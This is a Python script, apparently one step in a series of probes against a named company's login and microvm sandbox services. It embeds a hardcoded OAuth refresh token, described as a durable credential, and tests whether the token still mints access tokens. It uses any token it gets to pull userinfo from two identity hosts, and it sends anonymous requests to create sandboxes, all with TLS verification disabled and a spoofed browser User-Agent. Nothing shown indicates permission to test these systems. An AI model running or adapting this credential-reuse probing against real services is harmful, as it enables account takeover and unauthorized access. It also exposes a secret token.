#!/usr/bin/env python3
# Intent 690588 probe #7 (closing): (a) refresh_token from i656137 still mintable? (durable cred)
# (b) userinfo claims of our login-org user (explains "Client exception when getting user data")
# (c) canonical anonymous request against microvm (evidence) + spec title.
import json, ssl, socket, base64, urllib.parse, time

RT = "HLqZuBT6-QomN4cr2xOdVgfPYDrXS4Nz4ujuJo_Y"
CLIENT_OWN = "0oasqhyl6xezpLIL95d7"        # our own client (offline_access scope owner)
AS = "ausjngwm9gGd5l8vG5d6"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
IPMAP = {"microvm.circle.com": "3.212.0.93"}
_orig = socket.getaddrinfo
def gai(*a, **k):
    h = a[0]
    if h in IPMAP:
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (IPMAP[h], 443))]
    return _orig(*a, **k)
socket.getaddrinfo = gai

def http(host, method, path, body=None, ctype=None, extra=None):
    last = None
    for _ in range(3):
        try:
            s = socket.create_connection((host, 443), timeout=20)
            ss = ctx.wrap_socket(s, server_hostname=host)
            hd = "Host: %s\r\nUser-Agent: %s\r\nAccept: */*\r\nConnection: close\r\n" % (host, UA)
            if ctype: hd += "Content-Type: %s\r\n" % ctype
            for k, v in (extra or {}).items(): hd += "%s: %s\r\n" % (k, v)
            if body is not None: hd += "Content-Length: %d\r\n" % len(body)
            ss.sendall((method + " " + path + " HTTP/1.1\r\n" + hd + "\r\n").encode() + (body or b""))
            buf = b""
            while True:
                c = ss.recv(65536)
                if not c: break
                buf += c
            ss.close()
            head, _, b = buf.partition(b"\r\n\r\n")
            lines = head.decode("iso-8859-1").split("\r\n")
            st = int(lines[0].split()[1]); hdr = {}
            for L in lines[1:]:
                if ":" in L:
                    k, v = L.split(":", 1); hdr.setdefault(k.strip().lower(), v.strip())
            if "chunked" in (hdr.get("transfer-encoding") or ""):
                out = b""; i = 0
                while True:
                    j = b.find(b"\r\n", i)
                    if j < 0: break
                    ln = int(b[i:j].split(b";")[0], 16)
                    if ln == 0: break
                    out += b[j+2:j+2+ln]; i = j+2+ln+2
                b = out
            return st, hdr, b
        except Exception as e:
            last = e; time.sleep(1.5)
    return 0, {"_err": str(last)}, b""

# (a) refresh grant
for scope in ("openid profile email offline_access", None):
    p = {"grant_type": "refresh_token", "refresh_token": RT, "client_id": CLIENT_OWN}
    if scope: p["scope"] = scope
    st, hd, b = http("login.circle.com", "POST", "/oauth2/%s/v1/token" % AS,
                     urllib.parse.urlencode(p).encode(), "application/x-www-form-urlencoded")
    print("REFRESH scope=%r | %s | %s" % (scope, st, (b or b"")[:200]))
    try:
        d = json.loads(b)
    except Exception:
        d = {}
    if d.get("access_token"):
        at = d["access_token"]
        print("   AT len", len(at), "expires", d.get("expires_in"), "scope", d.get("scope"))
        st2, hd2, b2 = http("login.circle.com", "GET", "/oauth2/%s/v1/userinfo" % AS,
                            extra={"Authorization": "Bearer " + at})
        print("   USERINFO | %s | %s" % (st2, (b2 or b"")[:600]))
        st3, hd3, b3 = http("circlefin.okta.com", "GET", "/oauth2/v1/userinfo",
                            extra={"Authorization": "Bearer " + at})
        print("   USERINFO@circlefin | %s | %s" % (st3, (b3 or b"")[:250]))
        break

# (b) canonical anonymous request against microvm (evidence)
st, hd, b = http("microvm.circle.com", "GET", "/api/v1/")
print("MV /api/v1/ |", st, "|", (b or b"")[:160])
st, hd, b = http("microvm.circle.com", "POST", "/api/v1/sandboxes", b"{}", "application/json")
print("MV POST /sandboxes |", st, "|", (b or b"")[:120])
print("DONE")
